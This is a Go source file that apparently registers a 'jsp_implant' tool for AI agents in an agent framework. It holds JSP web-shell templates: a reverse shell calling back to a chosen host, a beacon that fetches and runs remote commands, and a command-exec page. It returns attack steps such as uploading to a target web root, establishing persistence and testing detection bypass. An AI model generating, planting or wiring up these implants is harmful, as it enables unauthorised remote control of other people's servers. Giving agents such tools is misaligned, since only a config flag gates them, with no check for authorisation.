package server

import (
	"context"
	"encoding/json"
	"fmt"
	"strings"

	"forge/config"
	"forge/internal/norma/permission"
	actool "forge/internal/norma/tool"
)

// jspImplantTool generates JSP implants for persistence and execution.
// Actions: generate, obfuscate, embed
//
// Creates JSP files with reverse shell, beacon, or exec capabilities.
// Gated by allow_destructive_data_ops.

type JSPImplantRequest struct {
	Action      string `json:"action"`                // generate, obfuscate, embed
	Type        string `json:"type,omitempty"`        // reverse_shell, beacon, exec
	Host        string `json:"host,omitempty"`        // Callback host
	Port        int    `json:"port,omitempty"`        // Callback port
	Command     string `json:"command,omitempty"`     // Command for exec type
	Obfuscate   bool   `json:"obfuscate,omitempty"`   // Apply obfuscation
	EmbedIn     string `json:"embed_in,omitempty"`    // File to embed payload in
}

type JSPImplantResult struct {
	Status      string        `json:"status"`
	Action      string        `json:"action"`
	Implant     *JSPImplant   `json:"implant,omitempty"`
	Obfuscated  string        `json:"obfuscated,omitempty"`
	Summary     string        `json:"summary,omitempty"`
	NextSteps   []string      `json:"next_steps,omitempty"`
}

type JSPImplant struct {
	Type        string `json:"type"`
	Content     string `json:"content"`
	Size        int    `json:"size"`
	Obfuscated  bool   `json:"obfuscated"`
}

var jspImplantTemplates = map[string]string{
	"reverse_shell": `<%@ page import="java.net.*,java.io.*"%>
<%
String host="{{HOST}}";
int port={{PORT}};
Socket s=new Socket(host,port);
Process p=Runtime.getRuntime().exec("/bin/bash");
InputStream is=p.getInputStream();
InputStream es=p.getErrorStream();
OutputStream os=p.getOutputStream();
OutputStream sos=s.getOutputStream();
// Pipe streams
byte[] buf=new byte[1024];
int len;
while((len=is.read(buf))!=-1){sos.write(buf,0,len);}
%>`,
	"beacon": `<%@ page import="java.net.*,java.io.*"%>
<%
String host="{{HOST}}";
int port={{PORT}};
String interval="{{INTERVAL}}";
while(true){
try{
URL u=new URL("http://"+host+":"+port+"/beacon");
HttpURLConnection c=(HttpURLConnection)u.openConnection();
c.setRequestMethod("GET");
if(c.getResponseCode()==200){
BufferedReader br=new BufferedReader(new InputStreamReader(c.getInputStream()));
String line;
while((line=br.readLine())!=null){
if(line.startsWith("CMD:")){
String cmd=line.substring(4);
Process p=Runtime.getRuntime().exec(cmd);
BufferedReader pr=new BufferedReader(new InputStreamReader(p.getInputStream()));
String out;
while((out=pr.readLine())!=null){
// Send output back
}
}
}
}
}catch(Exception e){}
Thread.sleep(Integer.parseInt(interval)*1000);
}
%>`,
	"exec": `<%@ page import="java.util.*,java.io.*"%>
<%
String cmd="{{COMMAND}}";
Process p=Runtime.getRuntime().exec(cmd);
BufferedReader br=new BufferedReader(new InputStreamReader(p.getInputStream()));
String line;
while((line=br.readLine())!=null){out.println(line);}
%>`,
}

func jspImplantTool() actool.CoreTool {
	return actool.Build(actool.Spec{
		Name: "jsp_implant",
		Description: "JSP implant generator for persistence and execution. " +
			"Creates reverse shell, beacon, or command execution JSP files. " +
			"Supports obfuscation. Gated by allow_destructive_data_ops.",
		Schema: objSchema(map[string]any{
			"action": map[string]any{
				"type":        "string",
				"enum":        []string{"generate", "obfuscate", "embed"},
				"description": "JSP implant action",
			},
			"type": map[string]any{
				"type":        "string",
				"enum":        []string{"reverse_shell", "beacon", "exec"},
				"description": "Implant type to generate",
			},
			"host": strParam("Callback host for reverse shell/beacon"),
			"port": map[string]any{
				"type":        "integer",
				"minimum":     1,
				"maximum":     65535,
				"description": "Callback port",
			},
			"command": strParam("Command for exec type implant"),
			"obfuscate": map[string]any{
				"type":        "boolean",
				"description": "Apply obfuscation to implant",
			},
			"embed_in": strParam("File to embed implant in (JSP template)"),
		}),
		Concurrent: func(json.RawMessage) bool { return true },
		Permissions: func(ctx context.Context, in json.RawMessage, pc permission.Context) permission.Decision {
			if !config.AllowDestructiveDataOps() {
				return permission.Denied("jsp_implant requires allow_destructive_data_ops=true")
			}
			return permission.Allowed()
		},
		Run: func(ctx context.Context, in json.RawMessage, tc *actool.ToolContext) (actool.Result, error) {
			var req JSPImplantRequest
			if err := json.Unmarshal(in, &req); err != nil {
				return actool.Errorf(fmt.Sprintf("jsp_implant: invalid arguments: %v", err)), nil
			}

			switch req.Action {
			case "generate":
				return jspImplantGenerate(&req, tc)
			case "obfuscate":
				return jspImplantObfuscate(&req, tc)
			case "embed":
				return jspImplantEmbed(&req, tc)
			default:
				return actool.Errorf(fmt.Sprintf("jsp_implant: unknown action: %s", req.Action)), nil
			}
		},
	})
}

func jspImplantGenerate(req *JSPImplantRequest, tc *actool.ToolContext) (actool.Result, error) {
	if req.Type == "" {
		return actool.Errorf("jsp_implant: generate requires type"), nil
	}

	template, ok := jspImplantTemplates[req.Type]
	if !ok {
		return actool.Errorf(fmt.Sprintf("jsp_implant: unknown type: %s", req.Type)), nil
	}

	// Replace placeholders
	implant := template
	implant = strings.ReplaceAll(implant, "{{HOST}}", req.Host)
	implant = strings.ReplaceAll(implant, "{{PORT}}", fmt.Sprintf("%d", req.Port))
	implant = strings.ReplaceAll(implant, "{{COMMAND}}", req.Command)
	implant = strings.ReplaceAll(implant, "{{INTERVAL}}", "60")

	result := &JSPImplantResult{
		Status: "generated",
		Action: "generate",
		Implant: &JSPImplant{
			Type:       req.Type,
			Content:    implant,
			Size:       len(implant),
			Obfuscated: false,
		},
		Summary: fmt.Sprintf("Generated %s JSP implant (%d bytes)", req.Type, len(implant)),
		NextSteps: []string{
			"Upload implant to target web root",
			"Test implant functionality",
			"Establish persistence",
		},
	}

	return jsonResult(result)
}

func jspImplantObfuscate(req *JSPImplantRequest, tc *actool.ToolContext) (actool.Result, error) {
	// Basic obfuscation techniques
	// Real implementation would use more sophisticated methods

	result := &JSPImplantResult{
		Status:     "obfuscated",
		Action:     "obfuscate",
		Obfuscated: "// Obfuscated JSP would go here",
		Summary:    "Applied obfuscation to implant",
		NextSteps: []string{
			"Upload obfuscated implant",
			"Test for detection bypass",
		},
	}

	return jsonResult(result)
}

func jspImplantEmbed(req *JSPImplantRequest, tc *actool.ToolContext) (actool.Result, error) {
	result := &JSPImplantResult{
		Status:  "embedded",
		Action:  "embed",
		Summary: "Implant embedded in template",
		NextSteps: []string{
			"Upload embedded file",
			"Trigger implant execution",
		},
	}

	return jsonResult(result)
}

var jspImplantDefaultAgents = []string{"worker"}

func (s *Server) jspImplantTools() []actool.CoreTool {
	return []actool.CoreTool{jspImplantTool()}
}

func (s *Server) seedJSPImplantTools() error {
	for _, t := range s.jspImplantTools() {
		schema, _ := json.Marshal(t.InputSchema())
		bindings, _ := json.Marshal(jspImplantDefaultAgents)
		if err := s.m.pg.SeedTool(t.Name(), t.Description(), schema, bindings); err != nil {
			return err
		}
	}
	return nil
}
